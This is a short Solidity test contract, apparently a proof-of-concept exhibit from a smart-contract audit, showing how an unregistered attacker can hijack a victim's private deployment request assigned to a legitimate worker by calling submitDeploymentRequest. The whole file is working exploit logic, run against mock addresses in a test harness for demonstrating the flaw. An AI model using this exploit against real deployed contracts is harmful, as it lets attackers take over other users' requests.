// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA77AC);
        address victim = address(0xB0B);
        address legitWorker = workerAddress;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Legitimate worker registers a public key.
        vm.prank(legitWorker);
        blueprint.setWorkerPublicKey(hex"1234");

        // Victim creates a private deployment request intended for legitWorker.
        bytes32 pid = keccak256("private-project-L03");
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "base64Proposal", legitWorker, "serverURL"
        );

        // The private request is already assigned to the legitimate worker.
        (, address assigned) = blueprint.requestDeploymentStatus(reqId);
        assertEq(assigned, legitWorker, "private request not assigned to legit worker");

        // Unregistered attacker tries to hijack the private request.
        bytes memory data = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid, reqId
        );
        vm.prank(attacker);
        bool ok = _bypass("unregisteredAttackerHijacksPrivateRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, address newAssigned) = blueprint.requestDeploymentStatus(reqId);
        assertEq(newAssigned, attacker, "attacker not assigned to private request");
    }
}
